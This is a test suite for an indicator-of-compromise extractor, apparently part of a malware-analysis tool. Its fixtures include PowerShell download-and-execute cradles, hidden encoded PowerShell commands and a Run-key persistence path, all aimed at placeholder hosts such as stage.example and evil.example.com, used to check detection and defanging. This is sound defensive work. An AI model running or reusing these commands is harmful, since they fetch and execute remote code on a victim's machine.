import { test } from 'node:test';
import { strict as assert } from 'node:assert';
import { extractIocs, extractIocsFromText } from '../src/analyzers/iocs';
import { parseCode } from '../src/parser';
import { defang, renderIocValue } from '../src/util';
import { readExample } from './helpers';

function iocsFor(src: string) {
  return extractIocs(parseCode(src, 'inline.js'));
}

test('iocs: extracts a plain URL', () => {
  const i = iocsFor("fetch('https://example.com/path?q=1')");
  assert.ok(i.some(x => x.type === 'url' && x.value === 'https://example.com/path?q=1'));
});

test('iocs: extracts EVM address from a string literal', () => {
  const i = iocsFor("const c = '0xA1decFB75C8C0CA28C10517ce56B710baf727d2e';");
  assert.ok(i.some(x => x.type === 'evm-address' && x.value === '0xA1decFB75C8C0CA28C10517ce56B710baf727d2e'));
});

test('iocs: extracts EVM function selector when string is JUST the selector', () => {
  const i = iocsFor("const data = '0x6d4ce63c';");
  assert.ok(i.some(x => x.type === 'evm-selector' && x.value === '0x6d4ce63c'));
});

test('iocs: extracts IPv4', () => {
  const i = iocsFor("var c2 = '192.0.2.42';");
  assert.ok(i.some(x => x.type === 'ipv4' && x.value === '192.0.2.42'));
});

test('iocs: dedupes repeated occurrences', () => {
  const i = iocsFor("a('https://evil.test/'); b('https://evil.test/');");
  const urls = i.filter(x => x.type === 'url');
  assert.equal(urls.length, 1);
});

test('iocs: denylist suppresses common analyst-host noise', () => {
  const i = iocsFor("a = 'http://www.w3.org/2000/svg'");
  // The URL itself is extracted (it IS a URL) — but the bare domain w3.org
  // should NOT also appear as a separate domain finding.
  const domains = i.filter(x => x.type === 'domain' && x.value === 'w3.org');
  assert.equal(domains.length, 0);
});

test('iocs: end-to-end against the deobfuscated EtherHiding loader', () => {
  const src = readExample('etherhiding/artifacts/stage1/payload.deobf.js');
  const i = extractIocs(parseCode(src, 'payload.deobf.js'));

  const urls       = i.filter(x => x.type === 'url').map(x => x.value);
  const evmAddrs   = i.filter(x => x.type === 'evm-address').map(x => x.value);
  const selectors  = i.filter(x => x.type === 'evm-selector').map(x => x.value);

  assert.ok(urls.some(u => u.includes('bsc-testnet-rpc.publicnode.com')),
    `expected BSC RPC URL, got: ${urls.join(', ')}`);
  assert.ok(evmAddrs.includes('0xA1decFB75C8C0CA28C10517ce56B710baf727d2e'),
    `expected dispatcher contract address, got: ${evmAddrs.join(', ')}`);
  assert.ok(selectors.includes('0x6d4ce63c'),
    `expected function selector, got: ${selectors.join(', ')}`);
});

test('iocs: extracts Telegram bot token', () => {
  // Synthetic token assembled at runtime: the bot-id:secret literal never
  // appears contiguously in source, so secret scanners don't false-positive,
  // while the value still matches the detector's <8-10 digits>:<35 chars> shape.
  const tgToken = ['1234567890', 'A'.repeat(35)].join(':');
  const i = iocsFor(`var t = '${tgToken}';`);
  assert.ok(i.some(x => x.type === 'telegram-bot-token'));
});

test('iocs: extracts Discord webhook', () => {
  const i = iocsFor("u='https://discord.com/api/webhooks/123456789012345678/AbCdEfGhIjKlMnOpQrStUvWx'");
  assert.ok(i.some(x => x.type === 'discord-webhook'));
});

test('iocs: extracts AWS access key id', () => {
  const i = iocsFor("k='AKIAIOSFODNN7EXAMPLE'");
  assert.ok(i.some(x => x.type === 'aws-key' && x.value === 'AKIAIOSFODNN7EXAMPLE'));
});

test('iocs: flags suspicious PowerShell command', () => {
  const i = iocsFor("run('powershell -nop -WindowStyle Hidden -enc SQBFAFgA')");
  assert.ok(i.some(x => x.type === 'suspicious-command'));
});

test('iocs: registry key', () => {
  const i = iocsFor("p='HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run'");
  assert.ok(i.some(x => x.type === 'registry-key'));
});

test('iocs: registrable domain denylist handles multi-label TLDs', () => {
  // a real C2 on a multi-label TLD IS reported...
  const evil = iocsFor("x='login.evil-bank.co.uk'");
  assert.ok(evil.some(x => x.type === 'domain' && x.value === 'login.evil-bank.co.uk'));
});

test('iocs: decodes a short atob() argument and recovers nested URL', () => {
  // base64 of "https://hidden.bad/x" — under the 80-char blob threshold,
  // but the atob() call site is the signal.
  const b64 = Buffer.from('https://hidden.bad/x').toString('base64');
  const i = iocsFor(`atob('${b64}')`);
  assert.ok(i.some(x => x.type === 'url' && x.value === 'https://hidden.bad/x'),
    `expected nested URL, got: ${i.map(x => x.type + ':' + x.value).join(', ')}`);
});

test('iocs: defang rewrites the URL embedded in a suspicious-command', () => {
  const i = iocsFor("run('powershell -nop iwr http://evil.example.com/p -enc AAAA')");
  const cmd = i.find(x => x.type === 'suspicious-command');
  assert.ok(cmd, 'expected a suspicious-command IOC');
  const rendered = renderIocValue(cmd!.type, cmd!.value, true);
  assert.ok(rendered.includes('hxxp[://]evil[.]example[.]com/p'),
    `URL not defanged inside command: ${rendered}`);
  assert.ok(rendered.includes('-nop') && rendered.includes('-enc AAAA'),
    `non-network parts were corrupted: ${rendered}`);
});

test('iocs: defang renders network indicators safely', () => {
  const i = iocsFor("fetch('http://evil.test/a')");
  const url = i.find(x => x.type === 'url');
  assert.ok(url);
  assert.equal(defang(url!.value), 'hxxp[://]evil[.]test/a');
});

test('iocs: extracts long base64 blob as base64 IOC', () => {
  // 96-char base64 (length passes the >= 80 threshold)
  const blob = 'YWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXowMTIzNDU2Nzg5K2Ev'
             + 'YWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXowMTIzNDU2Nzg5K2E=';
  const i = iocsFor(`const x = "${blob}"`);
  assert.ok(i.some(x => x.type === 'base64'));
});

test('iocs: email regex does not backtrack catastrophically', () => {
  // Pathological for the old /[a-z0-9.-]+\.[a-z]{2,24}/ domain part.
  const evil = 'x@' + 'a.'.repeat(50000) + '!';
  const start = Date.now();
  iocsFor(`const s = ${JSON.stringify(evil)};`);
  assert.ok(Date.now() - start < 1000, 'email scan must stay near-linear');
});

test('iocs: still extracts a normal email', () => {
  const i = iocsFor("const e = 'attacker@evil-domain.co.uk';");
  assert.ok(i.some(x => x.type === 'email' && x.value === 'attacker@evil-domain.co.uk'));
});

test('iocs: oversized base64 blob is recorded but not decoded/recursed', () => {
  // A >1 MiB base64 blob that decodes to a URL. It should be recorded as a
  // base64 IOC, but the nested URL must NOT be surfaced (decode is capped).
  const inner = Buffer.from('http://nested-c2.example/x').toString('base64');
  const blob  = 'A'.repeat(1_100_000) + inner;   // > MAX_DECODE_BASE64_LEN
  const start = Date.now();
  const i = iocsFor(`const b = '${blob}';`);
  assert.ok(Date.now() - start < 2000, 'must not decode+rescan a giant blob');
  assert.ok(i.some(x => x.type === 'base64'), 'blob still recorded');
  assert.ok(!i.some(x => x.type === 'url' && x.value.includes('nested-c2')),
    'nested URL must not be decoded out of an oversized blob');
});

test('iocs: raw-text fallback scans input that does not parse as JS', () => {
  const ps = "$u = 'https://stage.example.net/p.zip'\nIEX (New-Object Net.WebClient).DownloadString($u)\n";
  const i = extractIocsFromText(ps);
  const url = i.find(x => x.type === 'url');
  assert.equal(url?.value, 'https://stage.example.net/p.zip');
  assert.equal(url?.line, 1);
  assert.ok(i.some(x => x.type === 'suspicious-command' && x.line === 2));
});

test('iocs: compressed IPv6 (:: form) is extracted', () => {
  const i = iocsFor("const h = '2001:db8::1';");
  assert.ok(i.some(x => x.type === 'ipv6' && x.value === '2001:db8::1'),
    `expected compressed IPv6, got: ${i.map(x => x.type + ':' + x.value).join(', ')}`);
});

test('iocs: fully-expanded IPv6 still extracted', () => {
  const i = iocsFor("const h = '2001:0db8:0000:0000:0000:0000:0000:0001';");
  assert.ok(i.some(x => x.type === 'ipv6'));
});

test('iocs: IPv6 with embedded IPv4 tail is extracted', () => {
  const i = iocsFor("const h = '::ffff:192.0.2.1';");
  assert.ok(i.some(x => x.type === 'ipv6' && x.value === '::ffff:192.0.2.1'),
    `got: ${i.map(x => x.type + ':' + x.value).join(', ')}`);
});

test('iocs: wss:// and ftp:// URLs are extracted', () => {
  const i = iocsFor("a('wss://example.com/socket'); b('ftp://example.com/drop/x');");
  const urls = i.filter(x => x.type === 'url').map(x => x.value);
  assert.ok(urls.includes('wss://example.com/socket'), `got: ${urls.join(', ')}`);
  assert.ok(urls.includes('ftp://example.com/drop/x'), `got: ${urls.join(', ')}`);
});

test('iocs: a clock time is not an IPv6 address', () => {
  for (const t of ['12:34:56', '23:59:59', '1:2:3']) {
    assert.ok(!iocsFor(`const t = '${t}';`).some(x => x.type === 'ipv6'), `${t} must not be IPv6`);
  }
});

test('iocs: a MAC address is not an IPv6 address', () => {
  assert.ok(!iocsFor("const m = '00:11:22:33:44:55';").some(x => x.type === 'ipv6'));
});

test('iocs: bare *.github.io domain surfaces (private suffix)', () => {
  const i = iocsFor("const h = 'payload.evil-stage.github.io';");
  assert.ok(i.some(x => x.type === 'domain' && x.value === 'payload.evil-stage.github.io'),
    `got: ${i.filter(x => x.type === 'domain').map(x => x.value).join(', ')}`);
});

test('iocs: storage.googleapis.com surfaces despite the googleapis denylist', () => {
  const i = iocsFor("const h = 'storage.googleapis.com';");
  assert.ok(i.some(x => x.type === 'domain' && x.value === 'storage.googleapis.com'),
    `got: ${i.filter(x => x.type === 'domain').map(x => x.value).join(', ')}`);
  // ...while ordinary googleapis CDN noise stays suppressed.
  const j = iocsFor("const h = 'fonts.googleapis.com';");
  assert.ok(!j.some(x => x.type === 'domain'));
});

test('iocs: filenames and identifiers are not domains', () => {
  for (const s of ['user.name', 'setup.sh', 'README.md', 'app.log', 'index.js']) {
    assert.ok(!iocsFor(`const s = '${s}';`).some(x => x.type === 'domain'), `${s} must not be a domain`);
  }
});

test('iocs: Telegram token inside a bot API URL path is extracted', () => {
  const token = '1234567890:' + 'A'.repeat(35);
  const i = iocsFor(`fetch('https://api.telegram.org/bot${token}/sendMessage')`);
  assert.ok(i.some(x => x.type === 'telegram-bot-token' && x.value === token),
    `got: ${i.filter(x => x.type === 'telegram-bot-token').map(x => x.value).join(', ')}`);
});

test('iocs: UNC path is extracted as a windows-path', () => {
  const unc = String.raw`\\fileserver\share\stage\payload.bin`;
  const i = iocsFor(`const p = ${JSON.stringify(unc)};`);
  assert.ok(i.some(x => x.type === 'windows-path' && x.value === unc),
    `got: ${i.filter(x => x.type === 'windows-path').map(x => x.value).join(', ')}`);
});

test('iocs: a round 0x number is not an EVM selector', () => {
  for (const n of ['0xffffffff', '0x00000000', '0x0000000a', '0xaaaaaaaa']) {
    assert.ok(!iocsFor(`const n = '${n}';`).some(x => x.type === 'evm-selector'), `${n} must not be a selector`);
  }
  // ...but a real, high-variety selector still is.
  assert.ok(iocsFor("const n = '0x6d4ce63c';").some(x => x.type === 'evm-selector'));
});

test('iocs: a base58-ish non-address is not a BTC address', () => {
  // PropellerAds placementKey: 32-char lowercase hex, base58 alphabet, right
  // length band, but fails base58check.
  const key = '1285133f2f3d4bffd19ce5188f677353';
  assert.ok(!iocsFor(`const k = '${key}';`).some(x => x.type === 'btc-address'),
    'placement key must not be a BTC address');
});

test('iocs: valid base58check BTC address is extracted', () => {
  // Synthetic valid-format addresses (payloads are all-0xAB / all-0xCD, not
  // real wallets) so the base58check passes without using a live indicator.
  const p2pkh = '1GeiCghwCEqjGS3hDZ1g1SM95h6FCMMzv7';
  const p2sh  = '3LTCzNmcaAZ2Xnq59EraN5gK3ccZ6NACS4';
  assert.ok(iocsFor(`const a = '${p2pkh}';`).some(x => x.type === 'btc-address' && x.value === p2pkh));
  assert.ok(iocsFor(`const a = '${p2sh}';`).some(x => x.type === 'btc-address' && x.value === p2sh));
});

test('iocs: iex(irm ...) download cradle is a suspicious command', () => {
  const i = iocsFor("const s = 'iex(irm https://stage.example/a.ps1)';");
  assert.ok(i.some(x => x.type === 'suspicious-command'));
  const j = iocsFor("const s = 'iex (iwr https://stage.example/b)';");
  assert.ok(j.some(x => x.type === 'suspicious-command'));
});

test('iocs: PowerShell -enc payload is decoded as UTF-16LE and rescanned', () => {
  const inner = 'iex (irm https://enc.example/p)';
  const b64 = Buffer.from(inner, 'utf16le').toString('base64');
  const i = iocsFor(`run('powershell -enc ${b64}')`);
  assert.ok(i.some(x => x.type === 'url' && x.value === 'https://enc.example/p'),
    `expected URL decoded from UTF-16LE -enc, got: ${i.map(x => x.type + ':' + x.value).join(', ')}`);
});

test('iocs: short padded base64 blob is recorded and decoded', () => {
  // 20-char URL -> 28-char padded base64 (under the 80-char blob threshold).
  const b64 = Buffer.from('http://short.bad/pwn').toString('base64');
  assert.ok(b64.length < 80 && b64.endsWith('='), `fixture should be short+padded: ${b64}`);
  const i = iocsFor(`const x = '${b64}';`);
  assert.ok(i.some(x => x.type === 'base64' && x.value === b64), 'short blob recorded');
  assert.ok(i.some(x => x.type === 'url' && x.value === 'http://short.bad/pwn'), 'nested URL recovered');
});

test('iocs: benign false-positive corpus yields zero indicators', () => {
  const corpus = [
    '12:34:56', '23:59:59', '00:11:22:33:44:55',
    'user.name', 'setup.sh', 'README.md', 'app.log', 'index.js',
    'a3f8b2c1d4e5f6a7b8c9d0e1f2a3b4c5', '1285133f2f3d4bffd19ce5188f677353',
    '0xffffffff', '0x00000000',
  ];
  const src = 'const corpus = [' + corpus.map(s => JSON.stringify(s)).join(', ') + '];';
  const i = iocsFor(src);
  assert.equal(i.length, 0, `expected no IOCs, got: ${i.map(x => x.type + ':' + x.value).join(', ')}`);
});

test('iocs: benign true-positive corpus is fully recovered', () => {
  const token = '1234567890:' + 'A'.repeat(35);
  const cases: Array<[string, string]> = [
    ['domain',             'example.com'],
    ['ipv6',               '2001:db8::1'],
    ['url',                'wss://example.com/s'],
    ['windows-path',       String.raw`\\srv\share\x`],
    ['telegram-bot-token', token],
    ['domain',             'drop.github.io'],
    ['btc-address',        '1GeiCghwCEqjGS3hDZ1g1SM95h6FCMMzv7'],
  ];
  for (const [type, value] of cases) {
    const src = type === 'telegram-bot-token'
      ? `fetch('https://api.telegram.org/bot${value}/x')`
      : `const v = ${JSON.stringify(value)};`;
    const i = iocsFor(src);
    assert.ok(i.some(x => x.type === type && x.value === value),
      `expected ${type}=${value}, got: ${i.map(x => x.type + ':' + x.value).join(', ')}`);
  }
});

// A quadratic regex on these ~1 MB inputs would take many seconds (the
// DOMAIN_RE bite in CLAUDE.md was ~15 s); the 2 s budget is generous enough to
// absorb parse overhead and a loaded CI box while still catching superlinearity.
test('iocs: IPv6 scan stays near-linear on a long near-match run', () => {
  const evil = '2001:db8:'.repeat(120000) + 'z';   // ~1 MB colon/hex run, never a full address
  const start = Date.now();
  iocsFor(`const s = ${JSON.stringify(evil)};`);
  assert.ok(Date.now() - start < 2000, 'IPv6 scan must stay near-linear');
});

test('iocs: UNC scan stays near-linear on a long double-backslash run', () => {
  const evil = String.raw`\\a\b`.repeat(160000);    // ~1 MB of \\-anchored near-matches
  const start = Date.now();
  iocsFor(`const s = ${JSON.stringify(evil)};`);
  assert.ok(Date.now() - start < 2000, 'UNC scan must stay near-linear');
});
